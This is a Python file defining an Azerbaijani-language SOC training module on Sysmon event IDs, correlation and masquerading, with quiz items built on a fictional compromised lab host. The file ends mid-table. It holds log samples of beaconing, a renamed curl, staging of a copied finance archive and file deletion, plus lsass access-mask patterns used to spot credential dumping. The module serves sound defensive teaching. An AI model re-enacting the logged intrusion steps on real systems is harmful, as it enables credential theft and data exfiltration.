"""Windows Event Logs, module 7: Sysmon (architecture and configuration, events 1/5, 3/22, 11/23/26, 12/13/14, 7/8/10,
masquerading and OriginalFileName, Sysmon tampering, ProcessGuid-based correlation). Detection-oriented: every tool and
command appears only as it is seen in the logs; nothing here explains how to carry out an attack."""
from __future__ import annotations

from app.training.labdata import cds_corp as corp
from app.training.tracks.build import L, Q, S, T, X
from app.training.tracks.engine import Soc, TrackModule
from app.training.tracks.windows.ws_fin_07_sysmon import WS_FIN_07_SYSMON

# ---------------------------------------------------------------- 1. Overview

OVERVIEW = L(
    "sysmon-overview", "Sysmon nədir və niyə lazımdır?",
    "Sysmon (System Monitor) Microsoft Sysinternals-ın pulsuz alətidir: driver və xidmət kimi quraşdırılır, prosesləri, şəbəkə bağlantılarını, faylları, registry-ni, DNS sorğularını və başqa fəaliyyəti Microsoft-Windows-Sysmon/Operational loguna yazır. Windows-un daxili loglarında olmayan detalları (hash, ana prosesin command line-ı, prosesə bağlı şəbəkə bağlantısı) verir.",
    [
        S("Arxitektura",
          "• Sysmon64.exe xidməti (Sysmon64) və SysmonDrv kernel driver-i.\n"
          "• Konfiqurasiya XML faylı: hansı hadisələrin yazılacağını (include/exclude qaydaları) təyin edir; registry-də saxlanır.\n"
          "• Log: Applications and Services Logs → Microsoft → Windows → Sysmon → Operational.\n"
          "• Hadisələr SYSTEM adından yazılır; əsl istifadəçi EventData-dakı User sahəsindədir.\n"
          "• Sysmon heç nəyi bloklamır (EDR deyil); yalnız qeyd edir. İstisna: event 27/28 (FileBlockExecutable/Shredding) — bloklama rejimi, ayrıca konfiqurasiya tələb edir.",
          "Sysmon binaya quraşdırılmış əlavə kameralardır: qapını kilidləmir, amma kim, nə vaxt, hansı çanta ilə, hara getdi — hamısını çəkir.",
          note="Hər hadisənin System bölməsindəki User həmişə NT AUTHORITY\\SYSTEM-dir (Sysmon xidməti). İstifadəçini EventData-dakı User sahəsindən oxuyun.", kind="warn"),
        S("Əsas Event ID-lər",
          "Ən çox istifadə olunanlar:",
          "Hər kamera öz bucağını çəkir: biri qapını (proses), biri telefonu (şəbəkə), biri seyfi (registry).",
          table=[["ID", "Hadisə", "SOC üçün"],
                 ["1", "Process Create", "Hash, OriginalFileName, ParentCommandLine, ProcessGuid"],
                 ["3", "Network connection", "Prosesə bağlı TCP/UDP bağlantı"],
                 ["5", "Process terminated", "Prosesin ömrü"],
                 ["7", "Image loaded", "DLL yüklənməsi (məs. System.Management.Automation)"],
                 ["8", "CreateRemoteThread", "Başqa prosesə kod yeridilməsi əlaməti"],
                 ["10", "ProcessAccess", "lsass-a giriş (credential dumping)"],
                 ["11", "FileCreate", "Fayl yaradılması"],
                 ["12/13/14", "Registry", "Açar yaradılması/silinməsi, dəyər yazılması, ad dəyişməsi"],
                 ["15", "FileCreateStreamHash", "ADS, Zone.Identifier (internetdən gələn fayl)"],
                 ["17/18", "Pipe", "Named pipe yaradılması/qoşulma"],
                 ["22", "DNS query", "Prosesə bağlı DNS sorğusu"],
                 ["23/26", "FileDelete", "Silinmə (23: nüsxə arxivlənir, 26: yalnız qeyd)"],
                 ["4/16/255", "Xidmət/konfiqurasiya/xəta", "Sysmon-un özünə müdaxilə"]]),
        S("4688 ilə müqayisə",
          "Security 4688 və Sysmon 1 eyni anı yazır, amma fərqli detallarla:",
          "Eyni hadisənin iki fotoşəkli: biri qara-ağ (4688), digəri rəngli və yaxından (Sysmon 1).",
          table=[["Sahə", "4688", "Sysmon 1"],
                 ["Command line", "Siyasət açıqdırsa", "Həmişə"],
                 ["Ana prosesin command line-ı", "Yox", "ParentCommandLine"],
                 ["Hash", "Yox", "Hashes (SHA256, MD5, IMPHASH — konfiqurasiyaya görə)"],
                 ["Faylın daxili adı", "Yox", "OriginalFileName (PE versiya məlumatı)"],
                 ["Unikal ID", "PID (təkrarlanır)", "ProcessGuid (təkrarlanmır)"],
                 ["Token / elevation", "TokenElevationType, MandatoryLabel", "IntegrityLevel"]],
          note="WS-FIN-07-də Sysmon noyabrın 9-dan (pilot) işləyir: W1-də 4688-də command line olmayanda Sysmon 1-də artıq var idi.", kind="soc"),
    ],
    [
        Q("q1", "Sysmon hadisəsində əsl istifadəçini harada oxumaq lazımdır?",
          ["System bölməsindəki User (SYSTEM)", "EventData-dakı User sahəsi", "Computer", "Keywords"], 1,
          "Hadisəni Sysmon xidməti (SYSTEM) yazır; prosesin istifadəçisi EventData-dadır."),
        Q("q2", "Prosesin hansı şəbəkə bağlantısı qurduğunu hansı Sysmon hadisəsi göstərir?", ["1", "3", "11", "13"], 1,
          "Event 3 Network connection prosesə bağlıdır."),
        Q("q3", "Sysmon-un rolu hansıdır?",
          ["Zərərli faylları bloklayan antivirus", "Fəaliyyəti ətraflı qeyd edən monitorinq aləti", "Firewall", "SIEM"], 1,
          "Sysmon (27/28 istisna) yalnız qeyd edir."),
        Q("q4", "Sysmon 1-də olan, amma 4688-də olmayan sahə hansıdır?",
          ["NewProcessName", "ParentCommandLine və Hashes", "Creator Process ID", "SubjectUserName"], 1,
          "Ana prosesin command line-ı və hash-lər yalnız Sysmon-dadır."),
    ],
)

# ---------------------------------------------------------------- 2. Event 1 and 5

PROCESS = L(
    "sysmon-process", "Event 1 və 5: proseslər, ProcessGuid və hash",
    "Sysmon 1 hər yeni prosesi bütün kimlik məlumatları ilə yazır; Sysmon 5 onun bitdiyini. ProcessGuid isə Sysmon-un ən güclü korrelyasiya açarıdır: bir prosesin bütün hadisələrini (şəbəkə, fayl, registry, DNS) bir-birinə bağlayır.",
    [
        S("Sysmon 1 sahələri",
          "Ən vacib sahələr:",
          "Prosesin pasportu: adı, doğum yeri (Image), barmaq izi (Hashes), valideynləri (Parent*) və vəsiqənin üzərindəki əsl ad (OriginalFileName).",
          table=[["Sahə", "Mənası"],
                 ["ProcessGuid / ProcessId", "Unikal ID / Windows PID"],
                 ["Image", "Faylın diskdəki yolu"],
                 ["OriginalFileName, Description, Company", "Faylın daxilindəki versiya məlumatı (kompilyasiya vaxtı yazılıb)"],
                 ["CommandLine, CurrentDirectory", "Necə və hansı qovluqdan işə salınıb"],
                 ["User, LogonId, IntegrityLevel", "Kim adından, hansı sessiyada, hansı hüquqla"],
                 ["Hashes", "SHA256 (və konfiqurasiyaya görə MD5, IMPHASH)"],
                 ["ParentImage, ParentCommandLine, ParentProcessGuid", "Ana proses"]]),
        S("ProcessGuid niyə PID-dən yaxşıdır?",
          "Windows PID-ləri təkrar istifadə edir: bir neçə saat sonra 5212 nömrəsi tamam başqa prosesə verilə bilər. ProcessGuid isə prosesə ömürlük verilir və təkrarlanmır.\n"
          "Korrelyasiya: Sysmon 3, 7, 10, 11, 13, 22, 26 hadisələrinin hamısında ProcessGuid var. Bir prosesin ProcessGuid-i ilə filtr qurub onun bütün fəaliyyətini görə bilərsiniz.\n"
          "LogonGuid/LogonId prosesi Security 4624-dəki logon sessiyasına bağlayır (W2).",
          "PID otaq nömrəsidir (qonaq çıxanda başqasına verilir), ProcessGuid isə qonağın şəxsiyyət vəsiqəsinin nömrəsi.",
          code="Sysmon 1   ProcessGuid {95405415-...}  Image ...\\msedgeupd.exe\nSysmon 22  ProcessGuid {95405415-...}  QueryName upload-cdn-sync.example\nSysmon 3   ProcessGuid {95405415-...}  DestinationIp 203.0.113.77:443\nSysmon 5   ProcessGuid {95405415-...}  (bitdi)"),
        S("Hash ilə iş",
          "• Hash-i threat intelligence-də (məs. daxili TI platforması, VirusTotal kimi xidmətlərdə yalnız hash axtarışı) yoxlayın. Faylın özünü xarici xidmətlərə yükləməyin — məxfi məlumat ola bilər.\n"
          "• Eyni hash-i bütün şəbəkədə axtarın (SIEM: Hashes=*<sha256>*): başqa hostlarda da varmı?\n"
          "• Qanuni alətin hash-i qanuni olacaq: adı dəyişdirilmiş curl.exe-nin hash-i System32\\curl.exe ilə eynidir. Hash \"təmiz\" olsa da, kontekst (yol, ad, ana proses) şübhəlidir.\n"
          "• Sysmon 5 prosesin bitmə vaxtını verir: 1 → 5 arası müddət (məs. yükləmə nə qədər çəkdi).",
          "Barmaq izi adamı tanıdır, amma niyyətini demir: kassir də, oğru da eyni qapıdan keçə bilər.",
          note="WS-FIN-07-də upd_sync.exe-nin Sysmon 1 hash-i (08:54:58) CDS Lab Corp IOC siyahısındakı SHA256 ilə eynidir.", kind="soc"),
    ],
    [
        Q("q1", "Bir prosesin bütün Sysmon hadisələrini bir-birinə bağlamaq üçün ən etibarlı sahə hansıdır?",
          ["ProcessId", "ProcessGuid", "Image", "UtcTime"], 1, "ProcessGuid unikal və təkrarlanmayandır."),
        Q("q2", "Bu Sysmon 1-də nə diqqəti çəkir?",
          ["Heç nə", "Image adı msedgeupd.exe, amma OriginalFileName curl.exe; yol C:\\Users\\Public\\Libraries", "Hash yoxdur", "İstifadəçi SYSTEM-dir"], 1,
          "Fayl adı dəyişdirilib (masquerading) və qeyri-adi qovluqdadır.",
          context="Image: C:\\Users\\Public\\Libraries\\msedgeupd.exe\nDescription: The curl executable\nOriginalFileName: curl.exe\nParentImage: C:\\Users\\a.karimova\\AppData\\Roaming\\UpdSync\\upd_sync.exe"),
        Q("q3", "Şübhəli faylın hash-i ilə nə etmək düzgündür?",
          ["Faylı ictimai sandbox-a yükləmək", "Hash-i TI-də yoxlamaq və bütün şəbəkədə axtarmaq", "Hash-i silmək", "Heç nə"], 1,
          "Fayl məxfi ola bilər; hash axtarışı təhlükəsizdir."),
        Q("q4", "Sysmon 5 nə verir?", ["Prosesin bitmə vaxtı", "Şəbəkə bağlantısı", "Registry dəyişikliyi", "DNS"], 0,
          "Process terminated: 1 ilə birlikdə prosesin ömrünü göstərir."),
    ],
)

# ---------------------------------------------------------------- 3. Network: 3 and 22

NETWORK = L(
    "sysmon-network", "Event 3 və 22: şəbəkə bağlantıları və DNS",
    "Firewall və proxy hansı IP-nin hara qoşulduğunu göstərir, Sysmon 3 və 22 isə hostun içindən: hansı proses, hansı istifadəçi adından, hansı domen üçün. Beaconing, C2, lateral movement və exfiltration bu hadisələrlə prosesə bağlanır.",
    [
        S("Sysmon 3: Network connection",
          "Sahələr: Image, ProcessGuid, User, Protocol, Initiated (true = bu host başladıb), SourceIp/Port, DestinationIp/Port, DestinationHostname.\n"
          "Qeydlər:\n"
          "• Sysmon 3 bağlantının qurulmasını yazır, ötürülən bayt sayını yox. Həcmi firewall/proxy loglarından götürün.\n"
          "• DestinationHostname reverse DNS-dən gəlir və boş və ya yanlış ola bilər; domen üçün Sysmon 22-yə baxın.\n"
          "• Proxy işlədilirsə, Destination proxy-nin IP-si ola bilər (10.20.10.30:8080); son hədəf proxy logundadır.",
          "Telefon zənglərinin siyahısı: kim, hansı nömrəyə, nə vaxt zəng etdi. Amma nə qədər danışıldığını (bayt) operatorun hesabı göstərir.",
          table=[["Port", "Adətən", "Diqqət"],
                 ["443 / 80", "HTTPS / HTTP", "Brauzer olmayan proses, birbaşa IP"],
                 ["445", "SMB (fayl paylaşımı)", "Image = System (PID 4)"],
                 ["5985 / 5986", "WinRM (PowerShell remoting)", "İş stansiyasından serverə"],
                 ["3389", "RDP", "Lateral movement"],
                 ["53", "DNS", "DNS server olmayan ünvana"]]),
        S("SMB və \"System\" prosesi",
          "Fayl paylaşımına (\\\\server\\share) müraciət edəndə bağlantını proqram yox, Windows kernel-i qurur. Sysmon 3-də Image: System, ProcessId: 4, User: NT AUTHORITY\\SYSTEM görünür — hətta Excel, net use və ya cmd /c copy bunu istəsə belə.\n"
          "Nəticə: 445 bağlantısını prosesə bağlamaq üçün eyni anda (millisaniyələrlə) başlayan Sysmon 1 / 4688-ə baxın: 09:03:10 Excel, 10:04:11 net use, 10:10:20 copy.",
          "Poçt qutusuna məktubu poçtalyon aparır: zərfdə göndərənin adı yox, poçtun adı yazılır. Kim göndərdi — bunu növbədəki adamdan bilirik.",
          note="SMB bağlantısında Image=System görüb \"sistem prosesidir, normaldır\" demək yayılmış səhvdir.", kind="warn"),
        S("Sysmon 22 və beaconing",
          "Sysmon 22: QueryName (domen), QueryResults (IP-lər), Image. Domeni prosesə bağlayır: \"bu domeni brauzer yox, upd_sync.exe soruşub\".\n"
          "Beaconing əlamətləri (T1071.001):\n"
          "• Eyni proses → eyni IP:port, bərabər intervallarla (60 s ± bir neçə ms və ya kiçik jitter).\n"
          "• Brauzer olmayan proses, istifadəçi qovluğundan (AppData).\n"
          "• Saatlarla davam edir, istifadəçi aktivliyindən asılı deyil.\n"
          "Analiz: hadisələri vaxta görə sıralayın və ardıcıl vaxtların fərqini hesablayın.",
          "Hər dəqiqə eyni nömrəyə qısa zəng: \"Yeni tapşırıq var?\" — bu, söhbət yox, yoxlama siqnalıdır.",
          code="08:55:00  upd_sync.exe → 198.51.100.23:443\n08:56:00  upd_sync.exe → 198.51.100.23:443\n08:57:00  upd_sync.exe → 198.51.100.23:443\n...      (hər 60 saniyə, 10:15-ə qədər)"),
    ],
    [
        Q("q1", "Bu hadisədə SMB bağlantısını hansı proses istəyib?",
          ["System (kernel)", "Bunu Sysmon 3 demir; eyni anda başlayan prosesə (Sysmon 1 / 4688) baxmaq lazımdır", "lsass.exe", "svchost.exe"], 1,
          "SMB-ni kernel qurur; tələb edən proses vaxt korrelyasiyası ilə tapılır.",
          context="10:10:20.505  Sysmon 1  cmd.exe /c copy \\\\SRV-FS-01...\\Backup$\\fin_q4.zip C:\\Users\\Public\\Libraries\\q4.bin\n10:10:20.588  Sysmon 3  Image: System  PID 4  → 10.20.10.40:445"),
        Q("q2", "Sysmon 3 ötürülən məlumatın həcmini göstərirmi?",
          ["Bəli, Bytes sahəsində", "Xeyr; həcm firewall/proxy loglarından götürülür", "Yalnız HTTPS üçün", "Yalnız SMB üçün"], 1,
          "Sysmon 3 bağlantının qurulmasını yazır."),
        Q("q3", "Hansı nümunə beaconing-ə daha çox uyğundur?",
          ["chrome.exe müxtəlif saytlara qeyri-bərabər intervallarla", "AppData-dakı exe eyni IP:443-ə hər 60 saniyədə", "Outlook mail serverinə", "svchost DNS-ə"], 1,
          "Bərabər interval + qeyri-adi proses + eyni hədəf."),
        Q("q4", "Domen adını prosesə hansı hadisə bağlayır?", ["Sysmon 3", "Sysmon 22", "Sysmon 11", "Sysmon 7"], 1,
          "Sysmon 22 DNS sorğusunu ProcessGuid ilə yazır."),
    ],
)

# ---------------------------------------------------------------- 4. Files

FILES = L(
    "sysmon-files", "Event 11, 15, 23, 26: faylların yaradılması və silinməsi",
    "Fayl hadisələri hücumçunun alətləri harada saxladığını (staging), hansı faylları hazırladığını və izləri sildiyini göstərir. Sysmon 11 yaradılmanı, 23/26 silinməni, 15 isə əlavə məlumat axınlarını (ADS) yazır.",
    [
        S("Sysmon 11: FileCreate",
          "Sahələr: Image (faylı yaradan proses), TargetFilename, CreationUtcTime, ProcessGuid, User.\n"
          "Qeydlər:\n"
          "• Fayl yaradılanda bir dəfə yazılır; sonrakı yazmalar (məzmun dəyişikliyi) yazılmır.\n"
          "• CreationUtcTime fayl sisteminin vaxtıdır; hücumçu onu dəyişə bilər (timestomping, Sysmon 2 bunu yazır).\n"
          "• Konfiqurasiyalar adətən yalnız maraqlı yerləri yazır: Temp, AppData, Startup, Public, ProgramData, .exe/.dll/.ps1/.bat uzantıları.\n"
          "Şübhəli yerlər: C:\\Users\\Public\\*, C:\\ProgramData\\*, %TEMP%, %APPDATA%, C:\\Windows\\Temp, Startup qovluğu.",
          "Anbar jurnalı: kim, nə vaxt, hansı rəfə yeni qutu qoydu.",
          note="WS-FIN-07-də 10:10:20 cmd.exe C:\\Users\\Public\\Libraries\\q4.bin faylını yaradır: fin_q4.zip başqa ad və uzantı ilə. Uzantının dəyişdirilməsi fayl tipinə əsaslanan DLP qaydalarından yayınma ola bilər.", kind="soc"),
        S("Silinmə: 23 və 26",
          "• Sysmon 23 (FileDelete): fayl silinəndə onun nüsxəsi konfiqurasiyadakı ArchiveDirectory-yə (məs. C:\\Sysmon) köçürülür. Sübut qalır, amma disk tez dola bilər.\n"
          "• Sysmon 26 (FileDeleteDetected): yalnız qeyd — yol, hash, IsExecutable. Nüsxə saxlanmır.\n"
          "Hücumçular izləri silir (T1070.004 Indicator Removal: File Deletion). Silinmə hadisəsi özü sübutdur: hansı fayl, nə vaxt, hansı proses, hash.\n"
          "Archive qovluğu qorunmalıdır (yalnız SYSTEM), çünki zərərli fayllar orada saxlanır.",
          "23 — kağız zibil qutusuna atılır, amma təmizlikçi nüsxəsini arxivə qoyur; 26 — yalnız jurnalda \"filan kağız atıldı\" yazılır.",
          table=[["", "Sysmon 23", "Sysmon 26"],
                 ["Fayl nüsxəsi", "Bəli (ArchiveDirectory)", "Xeyr"],
                 ["Hash", "Bəli", "Bəli"],
                 ["Disk yükü", "Yüksək", "Aşağı"],
                 ["Tipik istifadə", "Seçilmiş uzantılar/qovluqlar", "Geniş monitorinq"]]),
        S("Sysmon 15 və Mark of the Web",
          "Brauzer və ya Outlook internetdən faylı saxlayanda yanına Zone.Identifier adlı ADS (Alternate Data Stream) yazır: ZoneId=3 (Internet), ReferrerUrl, HostUrl. Sysmon 15 bunu hash və məzmunla qeyd edir.\n"
          "SOC üçün: \"bu fayl haradan gəlib?\" sualına cavab. PowerShell (Invoke-WebRequest), curl, certutil kimi alətlər adətən MOTW yazmır — faylın Zone.Identifier-i olmaması da məlumatdır.\n"
          "MOTW Office makrolarını və SmartScreen-i işə salır; hücumçular onu konteynerlərlə (ISO, ZIP) yayındırmağa çalışır.",
          "Poçtla gələn bağlamanın üzərindəki \"xaricdən gəlib\" möhürü: möhür yoxdursa, bağlama başqa yolla gəlib.",
          code="Sysmon 15  TargetFilename: C:\\Users\\a.karimova\\Downloads\\report.pdf:Zone.Identifier\n           Contents: [ZoneTransfer]  ZoneId=3  HostUrl=https://portal.example/..."),
    ],
    [
        Q("q1", "Sysmon 26 ilə 23 arasındakı əsas fərq nədir?",
          ["26 faylın nüsxəsini saxlayır", "23 faylın nüsxəsini ArchiveDirectory-də saxlayır, 26 yalnız qeyd edir", "Fərq yoxdur", "23 yalnız registry üçündür"], 1,
          "23 sübutu saxlayır, 26 isə yalnız hadisəni."),
        Q("q2", "Bu iki hadisə nə göstərir?",
          ["Normal təmizlik", "Hücumçu staging faylını və alətini silib (T1070.004); hash-lər qalıb", "Antivirus faylları silib", "Windows yeniləməsi"], 1,
          "Ana proses implantdır; silinən fayllar əvvəl yaradılmış staging faylları.",
          context="10:14:50  Sysmon 26  Image: cmd.exe  TargetFilename: C:\\Users\\Public\\Libraries\\q4.bin  IsExecutable: false\n10:14:50  Sysmon 26  Image: cmd.exe  TargetFilename: C:\\Users\\Public\\Libraries\\msedgeupd.exe  IsExecutable: true"),
        Q("q3", "Sysmon 11 fayl məzmunu dəyişəndə yenidən yazılırmı?",
          ["Bəli, hər yazmada", "Xeyr, yalnız yaradılanda", "Yalnız .exe üçün", "Yalnız SYSTEM üçün"], 1,
          "FileCreate yalnız yaradılmanı (və ya üzərinə yazılaraq yenidən yaradılmanı) qeyd edir."),
        Q("q4", "Zone.Identifier ADS nəyi göstərir?",
          ["Faylın ölçüsünü", "Faylın internetdən gəldiyini (ZoneId, HostUrl)", "Faylın hash-ini", "Faylın sahibini"], 1,
          "Mark of the Web faylın mənbəyini qeyd edir."),
    ],
)

# ---------------------------------------------------------------- 5. Registry

REGISTRY = L(
    "sysmon-registry", "Event 12, 13, 14: registry",
    "Registry Windows-un konfiqurasiya bazasıdır: autostart açarları, xidmətlər, təhlükəsizlik siyasətləri, logging parametrləri. Sysmon 12/13/14 dəyişiklikləri prosesə bağlı yazır. Persistence (W8) və müdafiənin zəiflədilməsi (W9) əsasən burada iz qoyur.",
    [
        S("Hadisələr və sahələr",
          "• 12: açar və ya dəyər yaradıldı/silindi (EventType: CreateKey, DeleteKey, DeleteValue).\n"
          "• 13: dəyər yazıldı (EventType: SetValue) — Details sahəsində yeni dəyər (DWORD, mətn, binary-nin qısa forması).\n"
          "• 14: açar və ya dəyərin adı dəyişdirildi (RenameKey).\n"
          "TargetObject tam yoldur, amma qısaldılmış formada: HKLM, HKU\\<SID>\\... (istifadəçi hive-ı HKCU kimi yox, SID ilə görünür).",
          "Seyfdəki qovluqların jurnalı: hansı qovluq açıldı, hansı vərəqə nə yazıldı və kim yazdı.",
          code="EventType: SetValue\nImage: C:\\ProgramData\\Microsoft\\Windows Defender\\...\\MpCmdRun.exe\nTargetObject: HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Signature Updates\\AVSignatureVersion\nDetails: 1.421.512.0"),
        S("Monitorinq üçün vacib açarlar",
          "Konfiqurasiyalar bütün registry-ni yox, seçilmiş açarları yazır:",
          "Hər seyfə yox, yalnız açarların və möhürlərin saxlandığı seyflərə kamera qoyulur.",
          table=[["Açar", "Niyə vacibdir", "Modul"],
                 ["...\\CurrentVersion\\Run, RunOnce", "İstifadəçi logon-unda avtomatik işə salma", "W8"],
                 ["HKLM\\SYSTEM\\CurrentControlSet\\Services\\*", "Xidmətlər (ImagePath)", "W8"],
                 ["...\\Winlogon (Userinit, Shell)", "Logon prosesinə əlavə", "W8"],
                 ["...\\Image File Execution Options\\*\\Debugger", "Proses başlananda başqa proqram", "W8"],
                 ["HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\*", "Script Block/Module Logging", "W6, W9"],
                 ["HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\\*", "Defender-in söndürülməsi", "W9"],
                 ["HKLM\\SYSTEM\\CurrentControlSet\\Control\\Lsa", "Credential qorunması (RunAsPPL, WDigest)", "W9"]]),
        S("Qiymətləndirmə",
          "Hər registry dəyişikliyi üçün üç sual:\n"
          "1. Hansı proses yazıb? Defender-in MpCmdRun.exe-si Defender açarına — normal; istifadəçi qovluğundakı exe Run açarına — şübhəli.\n"
          "2. Hansı dəyər? Details-də AppData/Public/Temp-dəki fayl, powershell -enc, rundll32 ilə qeyri-adi DLL.\n"
          "3. Kontekst: dəyişiklik tiketi, proqram quraşdırılması, GPO yenilənməsi (svchost/gpsvc).\n"
          "Medium integrity proses HKLM-ə yaza bilmir; istifadəçi səviyyəsində persistence HKU\\<SID>\\...\\Run-da olur.",
          "Seyfə Defender-in işçisi Defender qovluğuna vərəq qoyur — normal. Kənar adam \"səhər işə düşən tapşırıqlar\" qovluğuna vərəq qoyur — həyəcan.",
          note="WS-FIN-07 slice-ında yeganə Sysmon 13 Defender signature yeniləməsidir (09:30). Implantın persistence dəyişikliklərini W8-də araşdıracaqsınız.", kind="tip"),
    ],
    [
        Q("q1", "Registry dəyərinin yazılmasını hansı Sysmon hadisəsi qeyd edir?", ["12", "13", "14", "11"], 1,
          "13 = Registry value set."),
        Q("q2", "Bu hadisəni qiymətləndirin.",
          ["Defender signature yeniləməsi: normal", "Defender söndürülüb", "Persistence", "Logging söndürülüb"], 0,
          "Defender-in öz aləti öz açarına versiya yazır.",
          context="EventType: SetValue\nImage: C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18.24090.11-0\\MpCmdRun.exe\nTargetObject: HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Signature Updates\\AVSignatureVersion\nDetails: 1.421.512.0\nUser: NT AUTHORITY\\SYSTEM"),
        Q("q3", "İstifadəçi registry açarları Sysmon-da necə görünür?",
          ["HKCU\\...", "HKU\\<istifadəçinin SID-i>\\...", "HKLM\\USERS", "Görünmür"], 1,
          "Sysmon HKCU-nu SID ilə yazır."),
        Q("q4", "Medium integrity proses HKLM\\...\\Run açarına yaza bilərmi?",
          ["Bəli, həmişə", "Adətən xeyr; admin hüququ lazımdır, ona görə HKU\\<SID>\\...\\Run istifadə olunur", "Yalnız gecə", "Yalnız PowerShell ilə"], 1,
          "HKLM yazmaq üçün yüksək hüquq lazımdır."),
    ],
)

# ---------------------------------------------------------------- 6. Image load, remote thread, process access

MEMORY = L(
    "sysmon-memory", "Event 7, 8, 10: DLL yüklənməsi, kod yeridilməsi və lsass",
    "Bu hadisələr prosesin \"içində\" baş verənləri göstərir: hansı DLL-lər yükləndi (7), başqa prosesdə thread yaradıldımı (8), başqa prosesin yaddaşına hansı hüquqla müraciət olundu (10). Həcmləri böyük ola bilər, ona görə konfiqurasiyalar onları məqsədli yazır.",
    [
        S("Sysmon 7: Image loaded",
          "Sahələr: Image (yükləyən proses), ImageLoaded (DLL), Hashes, Signed, Signature, SignatureStatus, OriginalFileName.\n"
          "İstifadə nümunələri:\n"
          "• System.Management.Automation.dll (PowerShell mühərriki) powershell.exe olmayan prosesdə: PowerShell-i öz daxilində işlədən alət (\"PowerShell without powershell.exe\").\n"
          "• Versiya: GAC_MSIL\\System.Management.Automation\\1.0.0.0 — PowerShell 2.0 (.NET 2.0 CLR); NativeImages_v4.0.30319 — 5.1.\n"
          "• İmzasız (Signed=false) DLL sistem prosesində, istifadəçi qovluğundan yüklənən DLL (DLL search order hijacking).",
          "Hər işçinin hansı alətləri götürdüyünün jurnalı: mühasib çəkic götürübsə, sual yaranır.",
          note="WS-FIN-07-də 10:06:58-də PID 8196 1.0.0.0 versiyalı System.Management.Automation.dll yükləyib: W6-dakı 2.0 downgrade-in Sysmon təsdiqi.", kind="soc"),
        S("Sysmon 8 və 10",
          "• 8 CreateRemoteThread: bir proses başqa prosesdə thread yaradır (SourceImage → TargetImage, StartAddress, StartModule). Kod yeridilməsinin (T1055) klassik əlamətidir; qanuni hallar azdır (bəzi antivirus/debug alətləri).\n"
          "• 10 ProcessAccess: bir proses başqa prosesə handle açır. Sahələr: SourceImage, TargetImage, GrantedAccess (hüquq maskası), CallTrace (hansı DLL-lərdən çağırılıb).\n"
          "lsass.exe-yə giriş credential dumping (T1003.001) üçün əsas göstəricidir.",
          "8 — kiminsə başqasının otağına girib onun masasında iş görməsi; 10 — başqasının otağının qapısını hansı açarla açdığı.",
          table=[["GrantedAccess", "Mənası", "Qiymətləndirmə"],
                 ["0x1000", "PROCESS_QUERY_LIMITED_INFORMATION", "Çox yayılmış, adətən normal (AV, task manager)"],
                 ["0x1400", "QUERY_INFORMATION + QUERY_LIMITED", "Adətən normal"],
                 ["0x1010", "QUERY_LIMITED + VM_READ", "Yaddaş oxuma: lsass üçün şübhəli"],
                 ["0x1410, 0x1438", "VM_READ ilə kombinasiyalar", "Credential dumping alətlərində tez-tez"],
                 ["0x1FFFFF", "PROCESS_ALL_ACCESS", "lsass üçün çox şübhəli"]]),
        S("lsass girişini qiymətləndirmək",
          "1. SourceImage: Defender (MsMpEng.exe), EDR, Windows-un öz prosesləri (svchost, wininit, csrss) — gözlənilən; istifadəçi qovluğundakı exe, rundll32, powershell, taskmgr (dump üçün) — yoxlanmalı.\n"
          "2. GrantedAccess: VM_READ (0x0010) varmı?\n"
          "3. CallTrace: UNKNOWN(...) hissələri (yaddaşdan yüklənmiş kod) və ya dbghelp.dll/dbgcore.dll (MiniDumpWriteDump) şübhəlidir.\n"
          "4. Ardınca fayl yaradılması (.dmp — Sysmon 11).\n"
          "Qarşısının alınması: LSA Protection (RunAsPPL), Credential Guard, ASR qaydası \"Block credential stealing from lsass\".",
          "Bank seyfinin qapısına kimin, hansı açarla yaxınlaşdığı: inkassatorun yoxlama açarı başqa, oğrunun açarı başqa.",
          code="SourceImage: ...\\Windows Defender\\Platform\\4.18.24090.11-0\\MsMpEng.exe\nTargetImage: C:\\Windows\\System32\\lsass.exe\nGrantedAccess: 0x1000\nCallTrace: ntdll.dll+a0d84|KERNELBASE.dll+5fdbe|...\\mpengine.dll+2f1a5c"),
    ],
    [
        Q("q1", "Bu Sysmon 10 hadisəsini qiymətləndirin.",
          ["Credential dumping", "Normal: Defender, yalnız 0x1000 (məhdud sorğu) hüququ, CallTrace Defender DLL-ləri", "Kod yeridilməsi", "Persistence"], 1,
          "0x1000-da yaddaş oxuma hüququ yoxdur və mənbə Defender-dir.",
          context="SourceImage: C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18.24090.11-0\\MsMpEng.exe\nTargetImage: C:\\Windows\\System32\\lsass.exe\nGrantedAccess: 0x1000"),
        Q("q2", "lsass-a girişdə hansı hüquq ən çox credential dumping-ə işarədir?",
          ["0x1000", "PROCESS_VM_READ (0x0010) olan maskalar, məs. 0x1010, 0x1410", "0x0", "Heç biri"], 1,
          "Parolları oxumaq üçün yaddaş oxuma hüququ lazımdır."),
        Q("q3", "System.Management.Automation.dll winword.exe prosesində yüklənib. Bu nə deməkdir?",
          ["Normal Office funksiyası", "PowerShell mühərriki powershell.exe olmadan işlədilir: araşdırılmalıdır", "Word yenilənib", "Heç nə"], 1,
          "Office-in PowerShell mühərrikini yükləməsi adi deyil."),
        Q("q4", "Sysmon 8 (CreateRemoteThread) hansı texnikanın əlamətidir?", ["T1055 Process Injection", "T1110", "T1021.006", "T1053.005"], 0,
          "Başqa prosesdə thread yaratmaq kod yeridilməsinin əsas üsuludur."),
    ],
)

# ---------------------------------------------------------------- 7. Masquerading

MASQ = L(
    "sysmon-masquerading", "Masquerading: ad, yol və OriginalFileName",
    "Hücumçular alətlərini tanış adlarla gizlədirlər: svchost.exe, msedgeupd.exe, OneDriveUpdate.exe. Bəzən zərərli fayl yox, Windows-un öz aləti (curl, certutil, rundll32) adı dəyişdirilib istifadə olunur ki, aşkarlama qaydaları (Image=*\\curl.exe) işləməsin. Sysmon 1-in OriginalFileName, hash və imza məlumatları bu oyunu açır.",
    [
        S("Masquerading növləri (T1036)",
          "Tanımaq üçün əsas variantlar:",
          "Başqasının forma geyinmiş adam: forma tanışdır, amma vəsiqəsindəki ad (OriginalFileName) və otağı (yol) uyğun gəlmir.",
          table=[["Alt texnika", "Nümunə", "Sysmon izi"],
